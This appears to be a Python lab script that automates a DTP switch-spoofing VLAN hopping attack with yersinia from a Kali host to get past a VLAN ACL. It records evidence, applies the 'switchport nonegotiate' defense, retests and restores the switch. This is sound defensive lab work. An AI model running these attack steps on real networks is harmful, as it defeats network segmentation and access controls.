import sys, time, re, subprocess, os; sys.path.insert(0, '.')
from sw import *
from lab import start_capture, stop_capture, TSHARK
import kali

CAP = 'evidence/vlan_hopping/'
EDIT = r"C:\Program Files\Wireshark\editcap.exe"
log = []


def note(t):
    t = time.strftime('%H:%M:%S ') + t; print(t, flush=True); log.append(t)


s = SW(); s.quiet(); pc1 = VP('PC1'); srv = VP('SRV20')
note('connected')


def acl_deny():
    out = s.show('show ip access-lists POLITICA_VLAN10')
    m = re.search(r'20 deny .*?\((\d+) match', out)
    return (int(m.group(1)) if m else 0), out


def trunk_out():
    return s.show('show interfaces trunk')


def fwd20(out):
    tail = out.split('forwarding state and not pruned')[-1]
    m = re.search(r'Gi0/1\s+(\S+)', tail)
    return bool(m) and '20' in re.split(r'[,]', m.group(1))


def dtp_start():
    kali.background('tail -f /dev/null | yersinia dtp -attack 1 -interface eth0', '/tmp/yersinia.log')


def dtp_stop():
    kali.run("killall -q yersinia; pkill -f 'tail -f /dev/null'; true")


def reset_port():
    s.config(['interface GigabitEthernet0/1', 'shutdown', 'no shutdown', 'exit']); time.sleep(10)


def wait_trunk_fwd(limit=120):
    """Return (s_until_trunk, s_until_vlan20_forwarding, output)."""
    t0 = time.time(); tt = None; out = ''
    while time.time() - t0 < limit:
        out = trunk_out()
        if 'Gi0/1' in out and tt is None:
            tt = int(time.time() - t0)
        if tt is not None and fwd20(out):
            return tt, int(time.time() - t0), out
        time.sleep(3)
    return tt, None, out


def vlan20(on):
    if on:
        kali.run('modprobe 8021q; ip link add link eth0 name eth0.20 type vlan id 20 2>/dev/null; '
                 'ip addr add 10.0.20.66/24 dev eth0.20 2>/dev/null; ip link set eth0.20 up')
    else:
        kali.run('ip link delete eth0.20 2>/dev/null; true')


def pings(n=5):
    out = kali.run(f'ping -c{n} -W2 10.0.20.11')
    m = re.search(r'(\d+) received', out)
    return (int(m.group(1)) if m else 0), out


# ---------- 1. Initial state ----------
dtp_stop(); vlan20(False)
P1 = block('SW1# show interfaces GigabitEthernet0/1 switchport', s.show('show interfaces GigabitEthernet0/1 switchport'))
P1 += block('SW1# show interfaces trunk (empty: no trunk)', trunk_out())
save_text(CAP + '01_vulnerable_port.txt', P1)
d0, a0 = acl_deny(); kp = kali.run('ping -c3 -W2 10.0.20.11'); d1, a1 = acl_deny()
P2 = block(f'SW1# show ip access-lists POLITICA_VLAN10 (before: deny = {d0})', a0)
P2 += block('kali$ ping -c3 10.0.20.11 (via gateway: filtered by the ACL)', kp)
P2 += block(f'SW1# show ip access-lists POLITICA_VLAN10 (after: deny = {d1}, +{d1 - d0})', a1)
P2 += block('PC1> ping 10.0.20.11 -c 3 (PC1 authorized)', pc1.run('ping 10.0.20.11 -c 3', timeout=90))
save_text(CAP + '02_policy_blocks.txt', P2)
note(f'step 1: ACL deny {d0}->{d1}')

# ---------- 2-3. Attack (full attempt 1) ----------
dtp_start()
tt, tf, tout = wait_trunk_fwd()
note(f'no defense attempt 1: trunk {tt} s, VLAN20 forwarding {tf} s')
T = block('kali$ tail -f /dev/null | yersinia dtp -attack 1 -interface eth0', kali.run('cat /tmp/yersinia.log'))
T += block(f'SW1# show interfaces trunk (trunk at {tt} s; VLAN 20 in STP forwarding at {tf} s)', tout)
T += block('SW1# show interfaces GigabitEthernet0/1 switchport | include Mode|Native|Negotiation',
           s.show('show interfaces GigabitEthernet0/1 switchport | include Mode|Native|Negotiation'))
save_text(CAP + '03_trunk_formed.txt', T)
vlan20(True)
d2, _ = acl_deny()
start_capture('SW1', 'KALI', 'vlanhop_access.pcap'); time.sleep(2)
ok1, po = pings(5)
time.sleep(2); p = stop_capture('SW1', 'KALI')
d3, a3 = acl_deny()
A = block('kali$ ip -br addr show eth0.20', kali.run('ip -br addr show eth0.20'))
A += block(f'kali$ ping -c5 10.0.20.11 (through eth0.20, VLAN 20)  ->  {ok1}/5', po)
A += block('SW1# show mac address-table vlan 20', s.show('show mac address-table vlan 20'))
A += block(f'SW1# show ip access-lists POLITICA_VLAN10 (deny before {d2}, after {d3})', a3)
A += block('SRV20> show arp', srv.run('show arp'))
tv = subprocess.run([TSHARK, '-r', p, '-Y', 'icmp', '-T', 'fields', '-E', 'header=y', '-e', 'frame.number', '-e', 'eth.src',
                     '-e', 'eth.dst', '-e', 'vlan.id', '-e', 'ip.src', '-e', 'ip.dst', '-e', 'icmp.type'],
                    capture_output=True, text=True).stdout
A += block('tshark -Y icmp (Gi0/1 <-> KALI cable): vlan.id = 20', tv)
save_text(CAP + '04_vlan20_access.txt', A)
subprocess.run([EDIT, '-F', 'pcapng', p, os.path.join(REPO, 'evidence', 'vlan_hopping', 'vlanhop_access.pcapng')], check=True)
note(f'no defense attempt 1: ping VLAN20 {ok1}/5, ACL deny {d2}->{d3}')
res_sin = [(tt, tf, ok1)]

for i in (2, 3):
    dtp_stop(); vlan20(False); reset_port()
    dtp_start(); tt, tf, _ = wait_trunk_fwd(); vlan20(True); ok, _ = pings(5)
    res_sin.append((tt, tf, ok)); note(f'no defense attempt {i}: trunk {tt} s, fwd {tf} s, ping {ok}/5')

# ---------- 4. Defense (attack active) ----------
errs = s.config(['interface GigabitEthernet0/1', 'switchport mode access', 'switchport access vlan 10',
                 'switchport nonegotiate', 'exit',
                 'interface range GigabitEthernet0/0 , GigabitEthernet0/2', 'switchport nonegotiate', 'exit'])
DF = block('Defense applied (errors)', str(errs or 'none'))
DF += block('SW1# show interfaces GigabitEthernet0/1 switchport', s.show('show interfaces GigabitEthernet0/1 switchport'))
note('defense applied')

# ---------- 5. Repeat ----------
time.sleep(40)
DF += block('SW1# show interfaces trunk (40 s later, yersinia still attacking)', trunk_out())
save_text(CAP + '05_defended_port.txt', DF)
okd, pd = pings(5)
F = block(f'kali$ ping -c5 10.0.20.11 through eth0.20 with the defense -> {okd}/5', pd)
F += block('SW1# show mac address-table vlan 20', s.show('show mac address-table vlan 20'))
F += block('kali$ ping -c3 10.0.10.1 (Kali back in VLAN 10)', kali.run('ping -c3 -W2 10.0.10.1'))
F += block('PC1> ping 10.0.20.11 -c 5 (legitimate traffic)', pc1.run('ping 10.0.20.11 -c 5', timeout=120))
save_text(CAP + '06_ping_vlan20_fails.txt', F)
res_con = [('Gi0/1' in trunk_out(), okd)]
note(f'with defense attempt 1: trunk={res_con[0][0]}, ping {okd}/5')
for i in (2, 3):
    dtp_stop(); reset_port(); dtp_start(); time.sleep(40)
    tr = 'Gi0/1' in trunk_out(); ok, _ = pings(5)
    res_con.append((tr, ok)); note(f'with defense attempt {i}: trunk={tr}, ping {ok}/5')

# ---------- 6. Restore (quick commands, without configure replace) ----------
dtp_stop(); vlan20(False)
s.config(['interface GigabitEthernet0/1', 'no switchport nonegotiate', 'switchport mode dynamic auto', 'exit',
          'interface range GigabitEthernet0/0 , GigabitEthernet0/2', 'no switchport nonegotiate', 'exit'])
reset_port()
R = block('SW1# show interfaces GigabitEthernet0/1 switchport | include Mode|Negotiation',
          s.show('show interfaces GigabitEthernet0/1 switchport | include Mode|Negotiation'))
R += block('SW1# show interfaces trunk', trunk_out())
R += block('SW1# show archive config differences nvram:startup-config system:running-config',
           s.show('show archive config differences nvram:startup-config system:running-config'))
R += block('kali$ ping -c3 10.0.10.1', kali.run('ping -c3 -W2 10.0.10.1'))
R += block('kali$ ping -c3 10.0.20.11 (filtered again)', kali.run('ping -c3 -W2 10.0.20.11'))
R += block('PC1> ping 10.0.20.11 -c 5', pc1.run('ping 10.0.20.11 -c 5', timeout=120))
save_text(CAP + '07_restore.txt', R)
note(f'METRICS no defense (trunk s, fwd s, ping/5): {res_sin}')
note(f'METRICS with defense (trunk?, ping/5): {res_con}')
save_text(CAP + '00_run_summary.txt', '\n'.join(log))
note('END')
